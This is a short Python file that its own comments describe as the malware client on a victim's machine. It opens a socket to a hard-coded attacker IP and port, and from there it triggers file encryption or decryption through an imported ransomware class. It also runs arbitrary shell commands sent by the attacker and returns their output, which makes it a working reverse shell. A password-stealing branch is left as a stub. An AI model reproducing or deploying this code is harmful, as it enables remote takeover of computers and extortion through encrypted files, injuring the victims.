import socket
import subprocess
import os
from ransomware import Ransomware

# Client acts as the malware on the victim's machine
ATTACKER_IP = "192.168.1.114"
ATTACKER_PORT = 1234

with socket.socket() as soc:
    try:
        # Connect to the attacker and wait for a command
        soc.connect((ATTACKER_IP, ATTACKER_PORT))  
        rans = Ransomware()
        result = "no output"
        while True:
            command = soc.recv(256).decode()
            if command.lower() == "q":
                break 
            if command == "encrypt":
                rans.execute_encryption()
            elif command == "decrypt":
                rans.execute_decryption()
            elif command == "steal passwords":
                #run password_stealing
                pass
            else:
                if command[:2] == "cd" and len(command) > 2:
                    try:
                        os.chdir(command[3:])
                        result = os.getcwd()
                    except FileNotFoundError as e:
                        result = str(e)
                    soc.send(result.encode())
                    continue
                # Execute the command and send back the output
                process = subprocess.run(
                    command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE
                )
                result = process.stdout + process.stderr
            soc.send(result or b"No output")
    except Exception as e:
        print(f"Error: {e}")
